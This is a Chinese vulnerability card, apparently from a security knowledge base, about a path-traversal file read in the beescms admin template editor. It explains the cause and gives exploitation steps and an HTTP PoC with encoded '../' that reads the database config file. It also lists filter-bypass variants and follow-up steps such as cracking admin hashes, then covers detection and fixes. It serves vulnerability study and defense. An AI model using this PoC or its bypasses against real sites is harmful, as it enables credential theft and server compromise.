---
id: web-php-file-inclusion-beescms-admin-template-file-traversal-read
title: beescms 后台 admin_template.php?action=xg 模板 file 参数穿越：CMS_PATH 拼接后 fopen/fread 读取任意文件（含数据库配置）
type: scenario
domain: web
path: web/php/file-inclusion
technique: template-file-param-traversal-read
aliases:
- beescms 任意文件读取
- admin_template 读取文件
- file=template/default/../../data/confing.php
- 模板修改 读文件
- 模板路径穿越
tags:
- php
- file-read
- arbitrary-file-read
- path-traversal
- backend
- cms
- config-disclosure
cve: []
severity: high
confidence: high
status: verified
created: '2026-11-15'
updated: '2026-11-15'
verification:
  verified_by: verifier-V794
  verified_at: '2026-11-15T01:54:19+08:00'
  notes: 已对照原文与图52-56核对：admin_template.php action=xg 的 file 直接拼 CMS_PATH 后 fopen('r+')/fread 回显，file=template/default/%2e%2e/%2e%2e/data/confing.php 读出数据库配置与原文一致；未复跑，r+ 依赖目标文件可写。
---

## 一句话结论

beescms 后台 `admin/admin_template.php?action=xg` 把 `$_GET['file']` 直接拼到 `CMS_PATH` 后 `fopen($path,'r+')` 并 `fread` 全文，再把内容交给模板修改页渲染；`file` 未做 `basename`/目录限制，传入 `template/default/../../data/confing.php` 即可穿越读取数据库配置文件等任意可写文件。

## 原理

- 代码形态：`$file = $_GET['file']; $path=CMS_PATH.$file; if(!$fp=@fopen($path,'r+')){err('模板打开失败...')} flock($fp,LOCK_EX); $str=@fread($fp,filesize($path)); ... include('template/admin_template_xg.php');`。
- `CMS_PATH` 是站点根目录，正常 `file` 为 `template/default/article_content.html` 这类模板相对路径；代码只做字符串拼接，没有 `realpath()` 归一化，也没有检查结果是否位于模板目录内，`..` 可以被内核正常解析。
- `fopen($path,'r+')` 以读写方式打开但不截断：读文件内容不要求目标是模板；`filesize()` + `fread()` 取全文，随后 `admin_template_xg.php` 把 `$str` 放进「模板修改」的编辑区回显。代码对内容做了少量 HTML 实体替换（`&`、引号、尖括号），但仍然是明文展示，足够读取配置源码。
- 由于 `r+` 需要目标文件对 Web 进程可写，本卡在 Windows/phpstudy 这类全站可写的部署中最稳定；Linux 上以 Web 可写的配置/模板/缓存文件为主。
- 可复用价值：模板编辑类功能常把「文件路径」暴露为 GET/POST 参数，只按功能目录设计、不做前缀校验；一旦可穿越，就能读 `data/` 下的数据库配置文件、安装锁之外的配置、其它模板与源码，为后续连库、登录后台或进一步 getshell 提供凭据。

## 触发条件

- 攻击者持有后台会话且具备 `tpl_manage` 权限（默认超级管理员满足）。
- `admin_template.php` 的 `action=xg` 可访问，目标文件存在且 Web 进程有读写权限（`r+`）。
- 文件系统未禁用 `..` 穿越，`open_basedir` 未把目标目录排除。

## 利用步骤

1. 登录后台，进入「模板管理」，点任意模板的「修改」，抓包得到形如
   `GET /admin/admin_template.php?action=xg&nav=main&admin_p_nav=main_info&lang=cn&file=template/default/article_content.html` 的请求。
2. 把 `file` 替换为穿越路径：`template/default/../../data/confing.php`（`..` 可写成 `%2e%2e` 规避简单字符串检测）。
3. 响应中的模板编辑区即显示目标文件内容；读取 `DB_HOST`、`DB_USER`、`DB_PASSWORD`、`DB_NAME`、`DB_PRE` 等配置。
4. 用得到的数据库凭据直连 MySQL（若端口对外开放），或读取 `data/` 下缓存、其它配置；结合库中 `bees_admin` 的 MD5 口令爆破后台账号。
5. 还可读取日志、会话文件、模板源码，寻找上传/包含等后续利用点。

## PoC

```http
GET /admin/admin_template.php?action=xg&nav=main&admin_p_nav=main_info&lang=cn&file=template/default/%2e%2e/%2e%2e/data/confing.php HTTP/1.1
Host: target
Cookie: PHPSESSID=<admin session>
```

```php
// 响应编辑区回显（目标 data/confing.php 内容，节选）
define('DB_HOST','localhost');
define('DB_USER','root');
define('DB_PASSWORD','root');
define('DB_NAME','beescms');
define('DB_PRE','bees_');
```

## 变体与关联

- 变体：`file` 用 `....//`、`..%2f` 或 Windows 的 `..\\` 绕过简单的单次 `../` 过滤。
- 变体：若 `fopen` 模式改为 `r`（只读），Linux 上可读取的范围扩大到 `/etc/passwd` 等系统文件；本环境 `r+` 需可写。
- 关联：[[web-php-file-inclusion-beescms-admin-channel-save-backup-filename-traversal]] 是同 CMS 的「包含执行」形态，本卡是「读取展示」形态；[[web-php-file-inclusion-h3c-mds-syscorefile-filename-traversal-read]] 是不同产品上的同类前缀拼接读取。
- 边界：`file` 经 `basename()` 或 `realpath` 前缀校验、模板修改功能改用文件 ID 映射、目标文件不可写（`r+` 失败）时链断。

## 检测与防御

- 检测：`admin_template.php` 的 `file` 出现 `../`、`..\\`、`%2e%2e`、绝对路径或非模板后缀；后台出现读取 `data/`、配置文件的请求；模板编辑页回显非模板内容。
- 修复：`file` 只允许白名单模板名（`in_array` 到模板列表），拼接后 `realpath()` 校验必须位于 `CMS_PATH.'template/'` 下。
- 加固：模板编辑功能加二次鉴权；配置文件权限收紧、与模板目录隔离；`open_basedir` 限制；记录模板编辑接口的访问日志并告警异常路径。
